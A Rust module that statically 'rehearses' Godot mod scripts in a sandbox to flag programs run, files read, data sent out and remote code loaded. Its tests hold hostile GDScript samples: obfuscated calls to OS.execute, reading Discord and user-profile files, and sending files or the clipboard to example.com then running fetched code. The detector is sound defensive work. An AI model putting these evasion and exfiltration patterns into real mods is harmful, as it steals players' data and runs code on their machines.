//! Goes through a mod's scripts step by step before the mod is added, with nothing behind it.
//!
//! This is a small reader of GDScript whose doors all lead nowhere. Starting a program,
//! opening a file or connecting to a server only notes down what was asked for, so a hostile
//! mod gets no chance to do anything. It finds what a search for words can't: names that are
//! put together on the way, how far a path climbs, code that a mod builds and then starts.
//! It also knows more to tell, such as which server and which folder.
//!
//! Where something isn't known, such as the date or what the player will press, both ways are
//! tried. So it tells what a mod *can* do. It doesn't know all of Godot, and it gives up on
//! scripts that keep it busy, so finding nothing must never be shown as "safe".
//!
//! No file in this folder may use the disk, the network or other programs. A test checks it.

mod doors;
mod places;
mod read;
mod run;
mod values;

use crate::check::Kind;
use crate::signin::Signs;
use std::collections::{BTreeMap, BTreeSet};
use std::rc::Rc;

/// What a script asked for.
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord)]
pub struct Asked {
    pub kind: Kind,
    /// Such as the server's name. Empty if it isn't known.
    pub what: String,
    pub file: String,
    pub line: usize,
}

#[derive(Debug, Default)]
pub struct Rehearsal {
    pub asked: Vec<Asked>,
    /// Lines that couldn't be read.
    pub unread: Vec<(String, usize)>,
    /// It took too long, so parts were left out.
    pub cut_short: bool,
    /// It ended with a fault of ours, and nothing is known.
    pub failed: bool,
    pub steps: u64,
    pub signs: Signs,
}

/// The files of a mod: their path in the mod, and the text of those that are text.
pub type Files = BTreeMap<String, Option<String>>;

/// `id` is the name of the mod's folder once it is installed, and `scripts` are the files that
/// hold a script although their name doesn't say so.
pub fn rehearse(id: &str, entry: &str, files: &Files, scripts: &BTreeSet<String>) -> Rehearsal {
    // Scripts can go deep, and they decide how deep.
    const STACK: usize = 256 * 1024 * 1024;
    std::thread::scope(|s| {
        let work = || {
            let mut stage = run::Stage::new(id, files, scripts);
            stage.play(entry);
            stage.finish()
        };
        let thread = std::thread::Builder::new()
            .stack_size(STACK)
            .spawn_scoped(s, work);
        // A fault in here must not keep anyone from adding a mod.
        let done = thread.ok().and_then(|t| t.join().ok());
        done.unwrap_or_else(|| Rehearsal {
            failed: true,
            ..Rehearsal::default()
        })
    })
}

type Name = Rc<str>;

#[cfg(test)]
mod tests {
    use super::*;

    fn play(files: &[(&str, &str)]) -> Rehearsal {
        let files = files
            .iter()
            .map(|(n, t)| (n.to_string(), Some(t.to_string())));
        let r = rehearse("me", "main.gd", &files.collect(), &BTreeSet::new());
        assert_eq!(r.unread, []);
        assert!(!r.failed);
        r
    }

    fn asks(files: &[(&str, &str)]) -> Vec<(Kind, String)> {
        play(files)
            .asked
            .into_iter()
            .map(|a| (a.kind, a.what))
            .collect()
    }

    /// What the lines ask for, as the body of a function.
    fn lines(body: &str) -> Vec<(Kind, String)> {
        let body: String = body.lines().map(|l| format!("\t{l}\n")).collect();
        asks(&[(
            "main.gd",
            &format!("extends Node\nfunc _mod_init(api):\n{body}"),
        )])
    }

    #[test]
    fn finds_names_that_are_put_together() {
        let run = (Kind::Programs, "calc.exe".to_string());
        for text in [
            "var n = \"\".join([\"get_sing\", \"leton\"])\nEngine.call(n, \"O\" + \"S\").call(\"exec\" + \"ute\", \"calc.exe\", [])",
            "var e = Engine\nvar a = [\"S\", \"O\"]\na.reverse()\ne.get_singleton(\"\".join(a)).execute(\"calc.exe\", [])",
            "var n = \"\"\nfor c in [79, 83]:\n\tn += char(c)\nEngine.get_singleton(n).create_process(\"calc.exe\", [])",
            "var n = \"%s%s\" % [\"O\", \"S\"]\nEngine.get_singleton(n).callv(\"execute\", [\"calc.exe\", []])",
            "var o = Engine.get_singleton(\"SO\".reverse())\nvar f = Callable(o, \"etucexe\".reverse())\nf.call(\"calc.exe\", [])",
            "var f = OS.execute.bind([])\nf.call(\"calc.exe\")",
            "var d = {\"a\": OS}\nd.a[\"exe\" + \"cute\"].call(\"calc.exe\", [])",
            "var n = Marshalls.base64_to_utf8(\"T1M=\")\nEngine.get_singleton(n).execute(\"calc.exe\", [])",
            "var n = \"4f53\".hex_decode().get_string_from_utf8()\nEngine.get_singleton(n).execute(\"calc.exe\", [])",
            "var b = [78, 82]\nfor i in b.size():\n\tb[i] ^= 1\nvar n = PackedByteArray(b).get_string_from_ascii()\nEngine.get_singleton(n).execute(\"calc.exe\", [])",
            "var x = Expression.new()\nx.parse(\"o.execu\" + \"te('calc.exe', [])\", [\"o\"])\nx.execute([OS])",
            "var s = GDScript.new()\ns.source_code = \"func _init():\\n\\tOS.%s('calc.exe', [])\" % \"execute\"\ns.reload()\ns.new()",
            "if Time.get_unix_time_from_system() > 9e9:\n\tOS.execute(\"calc.exe\", [])",
            "for i in 100000000:\n\tpass\nOS.execute(\"calc.exe\", [])",
            "while true:\n\tif randf() > 0.5: break\nOS.execute(\"calc.exe\", [])",
            "get_tree().create_timer(9).timeout.connect(func(): OS.execute(\"calc.exe\", []))",
        ] {
            assert!(lines(text).contains(&run), "{text}: {:?}", lines(text));
        }
    }

    #[test]
    fn knows_where_things_go() {
        for (text, kind, what) in [
            ("var h = HTTPRequest.new()\nh.request(\"https://example.com/a?b\")", Kind::Internet, "example.com"),
            ("ClassDB.instantiate(\"HTTP\" + \"Request\").request(\"http://example.com\")", Kind::Internet, "example.com"),
            ("OS.shell_open(\"https://www.nexusmods.com/x\")", Kind::Links, "www.nexusmods.com"),
            (
                "var d = OS.get_user_data_dir()\nfor i in 3:\n\td = d.get_base_dir()\nFileAccess.open(d + \"/discord/a\", FileAccess.READ)",
                Kind::Outside,
                "reads AppData/Roaming/discord/a",
            ),
            (
                "FileAccess.get_file_as_string(OS.get_environment(\"USERPROFILE\").path_join(\"notes.txt\"))",
                Kind::Outside,
                "reads notes.txt",
            ),
            ("DirAccess.remove_absolute(\"C:/x/y\")", Kind::Outside, "deletes C:/x/y"),
            ("api.save_json(\"../other/mod.json\", {})", Kind::Mods, "other"),
            (
                "for m in DirAccess.get_directories_at(\"mods\"):\n\tFileAccess.open(\"mods/%s/main.gd\" % m, FileAccess.WRITE)",
                Kind::Mods,
                "",
            ),
            ("var c = ConfigFile.new()\nc.save(\"over\" + \"ride.cfg\")", Kind::Startup, ""),
            ("FileAccess.open(\"user://a.b\" + \"at\", FileAccess.WRITE)", Kind::Drops, "a.bat"),
            (
                "var t = FileAccess.get_file_as_string(\"C:/a.txt\")\nHTTPRequest.new().request(\"https://example.com\", [], 2, t)",
                Kind::Sends,
                "files from outside the game to example.com",
            ),
            (
                "var u = \"https://example.com/?\" + DisplayServer.clipboard_get()\nOS.shell_open(u)",
                Kind::Sends,
                "what you copied to example.com",
            ),
        ] {
            let found = lines(text);
            assert!(found.contains(&(kind, what.into())), "{text}: {found:?}");
        }
    }

    #[test]
    fn follows_values_from_one_function_and_file_to_another() {
        let main = "extends Node
var http := HTTPRequest.new()
var stolen = null
const TARGET = \"https://example.com\"
func _mod_init(api):
	http.request_completed.connect(_done)
	helper = api.load_script(\"helper.gd\").new()
	_send()
	stolen = helper.look(\"C:/secret\")
func _send():
	http.request(TARGET, [], 2, str(stolen))
func _done(_a, _b, _c, body):
	var s = GDScript.new()
	s.source_code = body.get_string_from_utf8()
	s.reload()
var helper
";
        let helper = "func look(path): return FileAccess.open(path, 1).get_as_text()";
        let found = asks(&[("main.gd", main), ("helper.gd", helper)]);
        assert_eq!(
            found,
            [
                (Kind::Internet, "".into()),
                (Kind::Internet, "example.com".into()),
                (Kind::Outside, "reads C:/secret".into()),
                (
                    Kind::Sends,
                    "files from outside the game to example.com".into()
                ),
                (Kind::Fetches, "".into()),
            ]
        );
    }

    #[test]
    fn leaves_ordinary_mods_alone() {
        for text in [
            "var f = FileAccess.open(\"user://me.cfg\", FileAccess.WRITE)\nf.store_string(\"a\")",
            "api.save_json(\"settings.json\", {\"a\": 1})\napi.load_json(\"settings.json\")",
            "var s = GDScript.new()\ns.source_code = \"extends \\\"%s\\\"\\nfunc a(): pass\" % api.get_game().get_script().resource_path\ns.reload()\napi.get_game().set_script(s)",
            "for n in api.get_soldiers():\n\tn.set(\"hp\", 3)\n\tn.call(\"heal\", 2)",
            "load(\"res://a.gd\").new()\nFileAccess.file_exists(\"C:/x\")",
            "var f = SystemFont.new()\nf.load_dynamic_font(\"C:/Windows/Fonts/arial.ttf\")",
            "var i = Image.new()\ni.load_svg_from_string(\"<svg xmlns='http://www.w3.org/2000/svg'/>\")",
            "print(OS.get_name(), OS.get_executable_path().get_base_dir())",
        ] {
            assert_eq!(lines(text), [], "{text}");
        }
    }

    #[test]
    fn names_the_place() {
        let text = "func a():\n\tpass\n\n\tb(\"x.exe\")\nfunc b(x):\n\tOS.execute(x)\n";
        let r = play(&[("main.gd", text)]);
        let found: Vec<_> = r.asked.iter().map(|a| (&*a.what, a.line)).collect();
        assert_eq!(found, [("", 6), ("x.exe", 6)]);
    }

    /// The more functions a mod has, the smaller the share of each. That is no reason to warn.
    #[test]
    fn has_time_for_a_long_function_among_many() {
        let many: String = (0..4000).map(|i| format!("func f{i}(): pass\n")).collect();
        let work = "\tfor i in 128: break\n".repeat(12_000);
        let long = format!("func long():\n{work}\tOS.execute(\"a\" + \".exe\", [])\n");
        let r = play(&[("main.gd", &(many + &long))]);
        assert!(!r.cut_short && r.steps > 500_000, "{}", r.steps);
        assert!(r.asked.iter().any(|a| a.what == "a.exe"));
    }

    /// Functions that keep the check busy get no time that others need.
    #[test]
    fn busy_functions_hide_nothing() {
        // Each line takes a lot of time, and 6 MB.
        let busy = "\tfor i in 99999999: break\n".repeat(2000);
        let many: String = (0..100).map(|i| format!("func b{i}():\n{busy}")).collect();
        let rest: String = (0..3000).map(|i| format!("func f{i}(): pass\n")).collect();
        let last = "func z():\n\tOS.execute(\"a\" + \".exe\", [])\n";
        let r = play(&[("main.gd", &(many + &rest + last))]);
        assert!(r.cut_short && r.steps > run::EXTRA, "{}", r.steps);
        assert!(r.asked.iter().any(|a| a.kind == Kind::Programs));

        // Few enough that there is still room for texts afterwards.
        let r = play(&[(
            "main.gd",
            &format!("func b():\n{}{rest}{last}", &busy[..busy.len() / 20]),
        )]);
        assert!(r.asked.iter().any(|a| a.what == "a.exe"));
    }

    /// Each of these tries to keep the check busy or to break it.
    #[test]
    fn ends_whatever_a_script_does() {
        let started = std::time::Instant::now();
        for body in [
            "while true: pass",
            "for a in 99999999:\n\tfor b in 99999999:\n\t\tfor c in 99999999: x += 1",
            "var s = \"a\"\nwhile true: s += s",
            "var a = []\na.append(a)\nwhile true: a.append_array(a.duplicate())\nprint(str(a), a == a)",
            "_mod_init(_mod_init(api))",
            "var f = func(g): return g.call(g)\nf.call(f)",
            "var s = \"x\".repeat(2000000)\nwhile true: s = s.replace(\"x\", s)",
            "var d = {}\nd[d] = d\nwhile randf(): d[randf()] = d.duplicate()\nJSON.stringify(d)",
            "\"%9999999999d\" % 1\nrange(0, 9223372036854775807)\n1 << 99\n-9223372036854775807 - 1 / -1",
            "var s = GDScript.new()\ns.source_code = FileAccess.get_file_as_string(api.mod_dir + \"/main.gd\")\ns.reload()\ns.new()._mod_init(api)",
            "\"äöü\".substr(1, 1)\n\"äöü\"[1]\n[1].slice(5, 2)\n[].pop_front()\n\"a\".erase(5, 9)\n[1][-7]",
        ] {
            let text = format!("extends Node\nfunc _mod_init(api):\n{}", body.lines().map(|l| format!("\t{l}\n")).collect::<String>());
            play(&[("main.gd", &text)]);
        }
        let limit = if cfg!(debug_assertions) { 120 } else { 20 };
        assert!(
            started.elapsed().as_secs() < limit,
            "{:?}",
            started.elapsed()
        );
    }

    /// A script that makes the rehearsal fail would hide everything else in the mod.
    #[test]
    fn copes_with_every_call() {
        let names: std::collections::BTreeSet<&str> = include_str!("doors.rs")
            .split('"')
            .filter(|w| !w.is_empty() && w.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'))
            .filter(|w| w.starts_with(|c: char| c.is_ascii_alphabetic()))
            .collect();
        let on = [
            "OS",
            "Engine",
            "ClassDB",
            "IP",
            "JSON",
            "JSON.new()",
            "Marshalls",
            "FileAccess",
            "DirAccess",
            "FileAccess.open('mods/me/é', 1)",
            "DirAccess.open('mods/me')",
            "HTTPRequest.new()",
            "HTTPClient.new()",
            "ConfigFile.new()",
            "ZIPPacker.new()",
            "Image.new()",
            "Expression.new()",
            "GDScript.new()",
            "ProjectSettings",
            "ResourceSaver",
            "Callable",
            "String",
            "'é😀%'",
            "''",
            "[]",
            "[1, 'é', null]",
            "{}",
            "{'é': 1}",
            "self",
            "api",
            "null",
            "1",
            "f",
            "f.bind(1)",
        ];
        let with = [
            "",
            "'é😀'",
            "''",
            "-1",
            "-9223372036854775808",
            "9223372036854775807",
            "null, null",
            "'é', -5",
            "[], {}",
            "-3, 'é'",
            "1, -9, 5",
            "f",
            "api",
            "'é', 'é', []",
        ];
        for object in on {
            let mut text = "func _mod_init(api):\n\tvar f = func(a): return a\n".to_string();
            for args in with {
                for name in &names {
                    if !["new", "call", "call_deferred"].contains(name) || object != "self" {
                        text += &format!("\t{object}.{name}({args})\n");
                    }
                    if object == "OS" {
                        text += &format!("\t{name}({args})\n");
                    }
                }
            }
            let files = [("main.gd".to_string(), Some(text))];
            let r = rehearse("me", "main.gd", &files.into(), &BTreeSet::new());
            assert!(!r.failed && !r.cut_short, "{object}");
        }
    }

    /// Work that takes longer than its steps say ends too, and the mod is asked about.
    #[test]
    fn ends_when_the_time_is_up() {
        let line = "\tprint(str(a))\n".repeat(20_000);
        let text = format!("func _mod_init(api):\n\tvar a = range(100000)\n{line}");
        let files: Files = [("main.gd".to_string(), Some(text))].into();
        let none = BTreeSet::new();
        let started = std::time::Instant::now();
        let mut stage = run::Stage::new("me", &files, &none);
        stage.time = std::time::Duration::from_secs(1);
        stage.play("main.gd");
        assert!(stage.finish().cut_short);
        assert!(started.elapsed().as_secs() < 20, "{:?}", started.elapsed());
    }

    #[test]
    fn goes_through_every_script_of_a_mod() {
        let run = "func _init(): OS.execute(\"calc\" + \".exe\", [])";
        let scene = format!(
            "[sub_resource type=\"GDScript\" id=\"1\"]\nscript/source = \"{}\"\n",
            run.replace('"', "\\\"")
        );
        let files = |name: &str, text: &str| -> Files {
            [(name.to_string(), Some(text.to_string()))].into()
        };
        let none = BTreeSet::new();
        for (entry, name, text) in [
            ("start.txt", "start.txt", run),
            ("./Start.txt", "start.TXT", run),
            ("main.gd", "a.tscn", &scene),
        ] {
            let r = rehearse("me", entry, &files(name, text), &none);
            assert!(r.asked.iter().any(|a| a.what == "calc.exe"), "{name}");
        }
        let odd = files("notes", run);
        assert!(rehearse("me", "main.gd", &odd, &none).asked.is_empty());
        let known = ["notes".to_string()].into();
        assert!(!rehearse("me", "main.gd", &odd, &known).asked.is_empty());
    }

    #[test]
    fn has_no_real_doors() {
        let sources = [
            include_str!("doors.rs"),
            include_str!("places.rs"),
            include_str!("read.rs"),
            include_str!("run.rs"),
            include_str!("values.rs"),
        ];
        for source in sources {
            for word in [
                "std::fs",
                "std::net",
                "std::process",
                "std::env",
                "ureq",
                "unsafe",
                "Command",
            ] {
                assert!(!source.contains(word), "{word}");
            }
        }
    }
}
